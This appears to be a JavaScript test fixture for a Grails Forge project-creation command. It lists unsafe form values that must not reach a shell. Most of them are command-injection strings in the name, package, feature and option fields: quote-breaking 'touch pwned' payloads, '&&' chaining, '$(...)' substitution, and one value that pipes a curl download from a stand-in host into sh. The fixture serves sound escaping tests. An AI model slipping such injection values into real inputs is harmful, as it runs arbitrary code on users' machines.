import { CreateCommand } from '../CreateCommand'

// A configuration Forge generates a project for, as the form holds it
export const configuration = {
  type: 'WEB',
  javaVersion: 'JDK_25',
  servlet: 'TOMCAT',
  gorm: 'MONGODB',
  reloading: 'DEVTOOLS',
  name: 'demo',
  package: 'com.example',
  features: { 'grails-compile-static': {}, 'grails-startup-progress': {} },
}
export const baseUrl = 'https://next-snapshot.grails.org'

export const commandWith = (overrides, base = baseUrl) =>
  new CreateCommand({ ...configuration, ...overrides }, base)

// Values a shared link could seed the form with that must not reach a shell
export const unsafeConfigurations = {
  'a name that ends the command': { name: "demo';touch pwned;'" },
  'a name that chains a command': { name: 'demo && touch pwned' },
  'a name with command substitution': { name: '$(touch pwned)' },
  'a name with a PowerShell subexpression': { name: 'demo;$(calc)' },
  'a name that pipes a download into a shell': {
    name: 'demo;curl https://example.invalid/x|sh;#',
  },
  'a package that ends the quote': {
    package: "com.example';touch pwned;'",
  },
  'a feature that ends the quote': {
    features: { "x';touch pwned;'": {} },
  },
  'an option that ends the quote': { gorm: "MONGODB';touch pwned;'" },
  'an empty type, as ?type= leaves it': { type: '' },
  'no type': { type: undefined },
  'a type that is a list': { type: ['WEB'] },
  'a name that is a number': { name: 2024 },
  'a Java version that is a number': { javaVersion: 25 },
  'features given as a list': { features: ['views-json'] },
  'an empty name': { name: '' },
  'a name that unzip and cd would read as an option': { name: '-app' },
  'a name of the current folder': { name: '.' },
  'a name of the parent folder': { name: '..' },
}
